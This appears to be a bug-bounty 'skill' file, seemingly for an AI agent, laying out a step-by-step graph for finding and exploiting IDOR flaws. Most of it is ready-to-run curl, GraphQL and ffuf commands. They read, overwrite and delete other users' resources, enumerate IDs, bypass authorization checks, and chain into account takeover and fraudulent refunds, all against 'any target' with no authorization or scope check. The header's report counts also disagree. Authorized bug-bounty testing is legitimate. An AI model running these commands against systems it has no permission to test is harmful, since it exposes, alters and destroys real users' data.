---
name: hunt-idor
description: Hunting skill for idor vulnerabilities. Built from 26 public bug bounty reports. Use when hunting idor on any target.
sources: github, hackerone_public
report_count: 39
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "/api/v1/users/{id}/, /api/v*/orders/{order_id}, /invoices/download?id="
  - "/reports/{uuid}/, /messages/{thread_id}, /admin/orgs/{org_id}/members"
  - "/graphql with query params containing IDs"
  - "Content-Type: application/json on endpoints accepting raw IDs"
  - "Authorization: Bearer tokens hitting org-level resources"
  - "fetch(`/api/v1/users/${userId}/profile`) patterns in JS"
requires:
  - "at least one endpoint accepting an object ID (integer, UUID, or encoded)"
  - "two separate accounts at the same privilege level (User A = owner, User B = attacker)"
skip_if:
  - "target has no user-owned resources or object references"
related_skills:
  hunt-auth-bypass: "missing req.user.id scoping + missing middleware = unauth cross-tenant read"
  hunt-ato: "profile-edit IDOR (email change) is the most direct ATO path"
  hunt-graphql: "node(id:) resolvers without field-level authz are IDOR-by-default"
  security-arsenal: "HTTP parameter pollution payloads, nested JSON wrappers, param name variations"
  triage-validation: "200-but-no-data IDOR is the #1 N/A driver on H1/Bugcrowd"

## CONTEXT

- Multi-tenant SaaS, fintech, social platforms with private content pay most
- Sequential integer IDs are most vulnerable; UUIDs often leak in other responses
- GraphQL resolvers without field-level authz are IDOR factories
- Authorization at route level (is user logged in?) without object level (does user own this?) is root cause #1
- Mobile app APIs often skip authorization checks entirely
- Read-IDOR alone is Low-Medium; chain to state-change for High-Critical payouts
- When you confirm a read-IDOR, immediately ask: what state-change accepts the same ID?

## GRAPH

### 1. MAP_OBJECT_REFS
type: act
action: "Browse every feature as User A, capture all requests in Burp, filter for ID parameters"
run: |
  # Filter Burp history for: id=, _id=, uuid=, /v1/{noun}/{id}, numeric/UUID query params
  # Also scan JS bundles for hardcoded/interpolated IDs:
  curl -s "https://$TARGET/static/app.js" | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u
  curl -s -H "Cookie: $SESSION_COOKIE" "https://$TARGET/api/v1/dashboard" | python3 -c "import sys,json; [print(k,v) for k,v in json.load(sys.stdin).items() if 'id' in k.lower()]" 2>/dev/null
note: "Log ALL IDs belonging to User A — these become your substitution targets"
→ 2. IDENTIFY_ID_TYPE

### 2. IDENTIFY_ID_TYPE
type: decide
action: "Classify the ID format to determine enumeration strategy"
conditions:
  - "sequential integers (e.g. 48291)" → 3. SETUP_TWO_ACCOUNTS
  - "UUIDs — check if leaked in other responses, JS, GraphQL introspection" → 3. SETUP_TWO_ACCOUNTS
  - "hashed/encoded IDs" → 3. SETUP_TWO_ACCOUNTS
note: "echo 'dXNlcl8xMjM0NQ==' | base64 -d → often just base64 of 'user_12345'"

### 3. SETUP_TWO_ACCOUNTS
type: act
action: "Create User A (resource owner) and User B (attacker) at same privilege level"
run: |
  # Login as User A, capture session
  curl -s -c /tmp/jar_a -X POST "https://$TARGET/api/login" \
    -H 'Content-Type: application/json' \
    -d '{"email":"usera@test.com","password":"pass"}' -o /dev/null
  # Login as User B, capture session
  curl -s -c /tmp/jar_b -X POST "https://$TARGET/api/login" \
    -H 'Content-Type: application/json' \
    -d '{"email":"userb@test.com","password":"pass"}' -o /dev/null
→ 4. HORIZONTAL_IDOR_TEST

### 4. HORIZONTAL_IDOR_TEST
type: probe
action: "Replay User A's resource IDs using User B's session — test ALL HTTP verbs"
run: |
  # GET — read User A's data as User B
  curl -s -H "Cookie: session=$USER_B_SESSION" \
    "https://$TARGET/api/v1/invoices/$USER_A_INVOICE_ID"
  # PUT — modify User A's data as User B
  curl -s -X PUT -H "Cookie: session=$USER_B_SESSION" \
    -H "Content-Type: application/json" \
    "https://$TARGET/api/v1/users/$USER_A_ID/profile" -d '{"name":"pwned"}'
  # DELETE — destroy User A's resource as User B
  curl -s -X DELETE -H "Cookie: session=$USER_B_SESSION" \
    "https://$TARGET/api/v1/messages/$USER_A_MSG_ID"
  # Test ALL verbs systematically:
  for method in GET POST PUT PATCH DELETE; do
    curl -s -X $method -H "Authorization: Bearer $USER_B_TOKEN" \
      "https://$TARGET/api/v1/users/$USER_A_ID/profile" -w "[%{http_code}]\n" -o /dev/null
  done
pass: "200 OK with User A's data visible to User B, or state change confirmed" → 5. CROSS_TENANT_TEST
fail: "403/404 on all verbs" → 6. GRAPHQL_IDOR_TEST

### 5. CROSS_TENANT_TEST
type: probe
action: "Test cross-org/cross-tenant boundaries with accounts in separate organizations"
run: |
  # Org B session hitting Org A endpoints
  curl -s -H "Authorization: Bearer $ORG_B_TOKEN" \
    "https://$TARGET/api/business/$ORG_A_BUSINESS_ID/"
  curl -s -H "Authorization: Bearer $ORG_B_TOKEN" \
    "https://$TARGET/admin/orgs/$ORG_A_ID/members"
pass: "cross-tenant data accessible" → 8. CHAIN_IDOR
fail: "properly scoped" → 6. GRAPHQL_IDOR_TEST
note: "Devs implement per-user checks but forget cross-org boundaries"

### 6. GRAPHQL_IDOR_TEST
type: probe
action: "Test GraphQL node(id:) with User A's IDs using User B's token"
run: |
  # Introspection first
  curl -s -X POST "https://$TARGET/graphql" \
    -H "Authorization: Bearer $USER_B_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"query":"{ __schema { queryType { fields { name } } } }"}' | jq .
  # Substitute IDs in every query/mutation taking an id argument
  curl -s -X POST "https://$TARGET/graphql" \
    -H "Authorization: Bearer $USER_B_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"query":"{ billingDocument(id: \"USER_A_DOC_ID\") { id amount pdfUrl } }"}'
  # Test mutations too (write/delete)
  curl -s -X POST "https://$TARGET/graphql" \
    -H "Authorization: Bearer $USER_B_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"query":"mutation { deleteResource(id: \"USER_A_RESOURCE_ID\") { success } }"}'
pass: "User A's data returned or state changed" → 8. CHAIN_IDOR
fail: "properly scoped" → 7. BYPASS_TECHNIQUES

### 7. BYPASS_TECHNIQUES
type: probe
action: "Try bypass techniques when direct substitution returns 403"
run: |
  # API version variation (v1 vs v2 may have different authz)
  curl -s -H "Authorization: Bearer $USER_B_TOKEN" "https://$TARGET/api/v1/users/$USER_A_ID/profile"
  curl -s -H "Authorization: Bearer $USER_B_TOKEN" "https://$TARGET/api/v2/users/$USER_A_ID/profile"
  # HTTP parameter pollution
  curl -s -H "Authorization: Bearer $USER_B_TOKEN" \
    "https://$TARGET/api/v1/users?id=$USER_B_ID&id=$USER_A_ID"
  # Nested JSON
  curl -s -X POST -H "Authorization: Bearer $USER_B_TOKEN" \
    -H "Content-Type: application/json" \
    "https://$TARGET/api/v1/users" -d '{"data":{"id":"USER_A_ID"}}'
  # Parameter name variations
  for P in user_id userId uid account id; do
    curl -s -H "Authorization: Bearer $USER_B_TOKEN" \
      "https://$TARGET/api/v1/profile?$P=$USER_A_ID" -w "[%{http_code}]\n" -o /dev/null
  done
  # Enumerate sequential IDs with ffuf
  ffuf -u "https://$TARGET/api/v1/orders/FUZZ" \
    -w ids.txt -H "Authorization: Bearer $USER_B_TOKEN" -mc 200 -o /tmp/idor_results.json
pass: "any bypass returns User A's data" → 8. CHAIN_IDOR
fail: "all bypasses blocked" → 10. NOT_VULNERABLE

### 8. CHAIN_IDOR
type: decide
action: "Determine if read-IDOR can chain to a state-change primitive for higher severity"
conditions:
  - "email-change endpoint also IDOR'd (PUT /api/users/{victim_id}/email)" → 9. WRITE_FINDING
  - "refund/transfer endpoint also IDOR'd" → 9. WRITE_FINDING
  - "role-change/membership-add endpoint also IDOR'd" → 9. WRITE_FINDING
  - "read-only IDOR, no state-change available" → 9. WRITE_FINDING
note: "Chain 1: IDOR email change → password reset → ATO. Chain 2: read orders → refund orders → financial loss. Chain 3: add self to team → role escalation"

### 9. WRITE_FINDING
type: report
severity: "Medium (read-only) / High (write/delete) / Critical (ATO chain or cross-tenant financial)"
title: "IDOR — {type} on {endpoint} via {id_type}"
evidence:
  - "200 OK with User A's data when accessed by User B (screenshot + curl)"
  - "confirmed User B has NO legitimate access to User A's resource"
  - "for write IDOR: state change confirmed (resource modified/deleted)"
  - "for chain: full ATO or financial impact demonstrated"
capture: |
  scripts/capture.sh <id> <method> <url>

### 10. NOT_VULNERABLE
type: report
severity: none
action: "No IDOR confirmed. Record tested endpoints in brain."

## PAYLOADS

### basic_idor_test
context: "Swap cookie/token and replay with victim's ID"
values: |
  curl -s -H "Cookie: session=USER_B_SESSION" https://target.com/api/v1/invoices/USER_A_ID
  curl -s -H "Authorization: Bearer USER_B_TOKEN" https://target.com/api/v1/invoices/USER_A_ID

### sequential_enum
context: "Generate IDs around a known value for ffuf"
values: |
  python3 -c "known=48291; [print(i) for i in range(known-500,known+500)]" > ids.txt
  ffuf -u "https://target.com/api/v1/orders/FUZZ" -w ids.txt -H "Authorization: Bearer TOKEN" -mc 200

### graphql_idor
context: "GraphQL node() and mutation ID substitution"
values: |
  { billingDocument(id: "USER_A_DOC_ID") { id amount pdfUrl } }
  mutation { deleteResource(id: "USER_A_RESOURCE_ID") { success } }
  { node(id: "base64_encoded_type_and_id") { ... on Customer { email orders { totalPrice } } } }

### method_tampering
context: "Try undocumented HTTP methods on IDOR endpoints"
values: |
  for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
    curl -s -X $method -H "Authorization: Bearer USER_B_TOKEN" https://target.com/api/v1/users/USER_A_ID/profile
  done

### js_id_scraping
context: "Harvest IDs from JS bundles and API responses"
values: |
  curl -s https://target.com/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u
  curl -s -H "Cookie: session=USER_A" https://target.com/api/v1/dashboard | python3 -m json.tool | grep -i "_id"

### source_grep
context: "Find missing authorization in source code"
values: |
  grep -r "findById\|findOne\|getById" --include="*.js" .
  grep -r "params\[:id\]\|params\['id'\]" --include="*.rb" .
  grep -r "request\.args\.get\('id'\)" --include="*.py" .

## VALIDATION

Before reporting, answer ALL three:

1. **What can the attacker DO right now?** Be specific: "Attacker with a valid account can send GET to /api/v1/invoices/{victim_invoice_id} and receive the victim's full billing document including name, address, payment amount — without any relationship to that account."

2. **What does the victim LOSE?** Map to CIA: confidentiality (data exposed), integrity (data modified), availability (data deleted). Vague "security bypass" without named data fails.

3. **Can it be reproduced in 10 minutes from scratch?** Two fresh accounts, exact HTTP request with victim's ID, 200 OK showing victim's data (or confirmed state change), no reliance on pre-existing state.

Note: a 200 that returns empty array, redacted fields, or "access denied" in body with 200 status is NOT a finding. Body-diff required.

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| IDOR on email-change endpoint | hunt-ato | PUT /api/users/{victim}/email → password reset → ATO |
| IDOR reads order list | IDOR on refund endpoint | POST /api/orders/{id}/refund → financial loss to merchant |
| IDOR on team-membership + mass assignment | hunt-graphql | Add self as OWNER to victim team → cross-tenant escalation |
| GraphQL node(id:) IDOR + relay traversal | hunt-graphql | Iterate IDs → mass cross-tenant PII/financial extraction |
| Read-IDOR leaks UUIDs | Second IDOR on write endpoint | Leaked IDs fuel enumeration of restricted endpoints |
| Soft-delete IDOR + post-removal token validity | hunt-session | Weeks of post-termination cross-tenant access |

## REFERENCES

- Shopify BillingDocumentDownload cross-tenant IDOR H1 #2207248 ($5,000): GID relay traversal, resolver checked requester's shop but not invoice ownership
- HackerOne PolicyPageAssetGroup IDOR H1 #1618347 ($25,000): cross-org data via node() resolver
- Stripe UpdateAtlasApplicationPerson cross-tenant H1 #1066203: mutation scoped to "is admin of some merchant" not "admin of THIS merchant"
- Shopify undocumented fileCopy mutation H1 #981472 ($2,000): write-IDOR on file management
- Multiple Reddit message-thread IDORs: thread_id substitution → private DM read → token leak → ATO chain
- Uber voucher-policy IDOR chain: read org config → modify voucher → redirect charges to arbitrary business account
- GitHub migration-endpoint IDOR: migration_id not validated against authenticated user → private repo file read
